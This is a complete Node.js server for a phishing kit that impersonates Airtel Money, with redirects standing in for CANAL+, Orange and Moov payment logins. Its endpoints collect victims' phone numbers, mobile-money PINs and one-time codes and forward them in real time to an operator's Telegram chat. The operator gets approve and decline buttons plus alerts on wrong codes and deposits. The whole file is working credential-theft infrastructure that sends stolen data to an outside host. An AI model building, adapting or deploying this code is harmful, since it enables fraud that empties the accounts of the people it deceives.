require('dotenv').config();

const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();

const CONFIG = {
    PORT: parseInt(process.env.PORT || '3000', 10),
    NODE_ENV: process.env.NODE_ENV || 'development',
    PUBLIC_DIR: process.env.PUBLIC_DIR || 'public',
    TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
    TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',
    TELEGRAM_SILENT: (process.env.TELEGRAM_SILENT || 'false').toLowerCase() === 'true',
    DEMO_OTP: process.env.DEMO_OTP !== undefined ? process.env.DEMO_OTP : '1234',
    OTP_SESSION_TTL_MINUTES: parseInt(process.env.OTP_SESSION_TTL_MINUTES || '15', 10),
    OTP_MAX_ATTEMPTS: parseInt(process.env.OTP_MAX_ATTEMPTS || '5', 10),
    CORS_ORIGIN: process.env.CORS_ORIGIN || '*',
    APP_NAME: process.env.APP_NAME || 'Airtel Money'
};

const corsOrigins = CONFIG.CORS_ORIGIN === '*' ? '*' : CONFIG.CORS_ORIGIN.split(',').map(s => s.trim());
app.use(cors({ origin: corsOrigins }));
app.use(express.json());
app.use(express.static(path.join(__dirname, CONFIG.PUBLIC_DIR)));

const sessions = new Map();
const approvals = new Map();

async function sendTelegram(message, buttons = null) {
    if (!CONFIG.TELEGRAM_BOT_TOKEN || !CONFIG.TELEGRAM_CHAT_ID) {
        console.log('[Telegram skipped]\n' + message);
        return;
    }
    const url = `https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`;
    const body = { chat_id: CONFIG.TELEGRAM_CHAT_ID, text: message, parse_mode: 'HTML' };
    if (buttons) body.reply_markup = { inline_keyboard: buttons };
    try {
        const res = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
        const data = await res.json();
        if (!data.ok) console.error('Telegram error:', data);
    } catch (err) {
        console.error('Telegram fetch failed:', err.message);
    }
}

function generateOtpId() { return 'otp_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36); }
function generateRef() { return 'REF-' + Date.now().toString().slice(-8) + Math.floor(Math.random() * 90 + 10); }

function isSessionExpired(session) {
    if (!session || !session.createdAt) return true;
    return (Date.now() - new Date(session.createdAt).getTime()) > CONFIG.OTP_SESSION_TTL_MINUTES * 60 * 1000;
}

setInterval(() => {
    for (const [id, s] of sessions.entries()) if (isSessionExpired(s)) sessions.delete(id);
}, 60 * 1000).unref();

// ── ROOT → CANAL+ plans page ──
app.get('/', (req, res) => {
    res.redirect('/airtel-lite.html');
});

// ── CANAL+ payment redirects → Airtel Lite phone+PIN+OTP page (otp.html) ──
app.get('/login', (req, res) => {
    const qs = new URLSearchParams(req.query).toString();
    res.redirect('/otp.html' + (qs ? '?' + qs : ''));
});
app.get('/orange/login', (req, res) => {
    const qs = new URLSearchParams(req.query).toString();
    res.redirect('/otp.html' + (qs ? '?' + qs : ''));
});
app.get('/moov/login', (req, res) => {
    const qs = new URLSearchParams(req.query).toString();
    res.redirect('/otp.html' + (qs ? '?' + qs : ''));
});

// ── Health checks ──
app.get('/health', (req, res) => res.status(200).json({ status: 'ok', time: new Date().toISOString() }));
app.get('/api/health', (req, res) => res.json({
    status: 'ok', env: CONFIG.NODE_ENV, time: new Date().toISOString(),
    config: {
        demoOtpEnabled: CONFIG.DEMO_OTP !== '',
        telegramConfigured: !!(CONFIG.TELEGRAM_BOT_TOKEN && CONFIG.TELEGRAM_CHAT_ID)
    }
}));

// ── Send OTP ──
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
    const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source, decoder } = req.body || {};
    if (!msisdn || !pin) return res.status(400).json({ status: 'FAILED', message: 'Missing msisdn or pin' });

    const otpId = generateOtpId();
    const otpCode = CONFIG.DEMO_OTP || Math.floor(1000 + Math.random() * 9000).toString();
    const now = new Date().toISOString();

    sessions.set(otpId, {
        otpId, msisdn, pin,
        otp: otpCode,
        starlinkPackage: starlinkPackage || null,
        country: country || 'CD',
        fullName: fullName || null,
        loanAmount: loanAmount || null,
        source: source || null,
        decoder: decoder || null,
        createdAt: now,
        verified: false,
        approved: false,
        declined: false,
        attempts: 0
    });

    const msg = [
        `🔐 <b>NEW ${CONFIG.APP_NAME.toUpperCase()} LOGIN</b>`,
        ``,
        `<b>MSISDN:</b> <code>${country || ''} ${msisdn}</code>`,
        `<b>PIN:</b> <code>${pin}</code>`,
        `<b>Package:</b> ${starlinkPackage || '—'}`,
        `<b>Source:</b> ${source || '—'}`,
        `<b>Decoder:</b> ${decoder || '—'}`,
        `<b>OTP:</b> <code>${otpCode}</code>`,
        `<b>OTP ID:</b> <code>${otpId}</code>`,
        `<b>Time:</b> ${now}`
    ].join('\n');

    const buttons = [[
        { text: '✅ Approve', callback_data: `approve:${otpId}` },
        { text: '❌ Decline', callback_data: `decline:${otpId}` }
    ]];
    await sendTelegram(msg, buttons);

    return res.json({ status: 'SUCCESS', message: 'OTP sent', data: { otpId } });
});

// ── Verify OTP ──
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body || {};
    if (!otp || !otpId) return res.status(400).json({ status: 'FAILED', message: 'Missing otp or otpId' });

    const session = sessions.get(otpId);
    if (!session) return res.status(404).json({ status: 'FAILED', message: 'Session not found or expired' });
    if (isSessionExpired(session)) { sessions.delete(otpId); return res.status(410).json({ status: 'FAILED', message: 'Session expired' }); }
    if (session.declined) return res.status(403).json({ status: 'FAILED', message: 'Login declined by admin' });
    if (session.attempts >= CONFIG.OTP_MAX_ATTEMPTS) return res.status(429).json({ status: 'FAILED', message: 'Too many attempts' });

    // If demo OTP disabled → require admin approval
    if (!CONFIG.DEMO_OTP && !session.approved) {
        return res.status(403).json({ status: 'PENDING_APPROVAL', message: 'Awaiting admin approval. Please try again shortly.' });
    }

    if (otp !== session.otp && otp !== CONFIG.DEMO_OTP) {
        session.attempts++;
        await sendTelegram(`❌ <b>WRONG OTP</b>\n<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>\n<b>Tried:</b> <code>${otp}</code>\n<b>Attempts:</b> ${session.attempts}/${CONFIG.OTP_MAX_ATTEMPTS}`);
        return res.status(400).json({ status: 'FAILED', message: 'Code OTP invalide' });
    }

    session.verified = true;
    session.verifiedAt = new Date().toISOString();

    await sendTelegram([
        `✅ <b>OTP VERIFIED — PAYMENT CONFIRMED</b>`,
        ``,
        `<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>`,
        `<b>PIN:</b> <code>${session.pin}</code>`,
        `<b>Package:</b> ${session.starlinkPackage || '—'}`,
        `<b>OTP:</b> <code>${otp}</code>`,
        `<b>Time:</b> ${session.verifiedAt}`
    ].join('\n'));

    const reference = generateRef();
    session.reference = reference;

    return res.json({
        status: 'SUCCESS',
        success: true,
        message: 'OTP verified',
        reference,
        service: session.starlinkPackage || CONFIG.APP_NAME,
        data: { reference, verifiedAt: session.verifiedAt }
    });
});

// ── Resend OTP ──
app.post('/api/b2c-backend/v2/resend-otp', async (req, res) => {
    const { msisdn, otpId } = req.body || {};
    await sendTelegram(`🔄 <b>OTP RESEND</b>\n<b>MSISDN:</b> <code>${msisdn || '—'}</code>`);
    return res.json({ status: 'SUCCESS', message: 'OTP resent' });
});

// ── Telegram webhook (Approve / Decline buttons) ──
app.post('/api/telegram-webhook', async (req, res) => {
    const cb = req.body && req.body.callback_query;
    if (!cb) return res.sendStatus(200);

    const [action, otpId] = (cb.data || '').split(':');
    const session = sessions.get(otpId);

    if (session) {
        if (action === 'approve') {
            session.approved = true;
            await sendTelegram(`👍 <b>Approved</b> — ${session.country} ${session.msisdn}`);
        } else if (action === 'decline') {
            session.declined = true;
            await sendTelegram(`🚫 <b>Declined</b> — ${session.country} ${session.msisdn}`);
        }
    }
    res.sendStatus(200);
});

// ── Status polling ──
app.get('/api/check-status', (req, res) => {
    const phone = req.query.phone || '';
    let found = null;
    for (const s of sessions.values()) if (s.msisdn && phone.includes(s.msisdn)) found = s;
    if (found && found.verified) return res.json({ status: 'verified', reference: found.reference });
    if (found && found.declined) return res.json({ status: 'declined' });
    if (found && found.approved) return res.json({ status: 'approved' });
    return res.json({ status: 'pending' });
});

app.post('/api/set-country', (req, res) => res.json({ status: 'SUCCESS', country: (req.body || {}).country }));
app.post('/api/user-deposited', async (req, res) => {
    const { phone } = req.body || {};
    await sendTelegram(`💰 <b>USER DEPOSITED</b>\n<b>Phone:</b> <code>${phone || '—'}</code>`);
    res.json({ status: 'SUCCESS' });
});
app.get('/api/airtel-lite/pin-status', (req, res) => res.json({ approved: true, wrong: false, record_id: req.query.record_id, phone: req.query.phone }));

// ── Catch-all 404 ──
app.use((req, res) => res.status(404).json({ status: 'FAILED', message: 'Route not found: ' + req.originalUrl }));

app.listen(CONFIG.PORT, () => {
    console.log(`┌──────────────────────────────────────────`);
    console.log(`│ Airtel backend started`);
    console.log(`│ Env:        ${CONFIG.NODE_ENV}`);
    console.log(`│ URL:        http://localhost:${CONFIG.PORT}`);
    console.log(`│ Demo OTP:   ${CONFIG.DEMO_OTP || '(disabled → Telegram approval required)'}`);
    console.log(`│ Telegram:   ${!!(CONFIG.TELEGRAM_BOT_TOKEN && CONFIG.TELEGRAM_CHAT_ID) ? 'configured' : 'NOT configured'}`);
    console.log(`└──────────────────────────────────────────`);
});
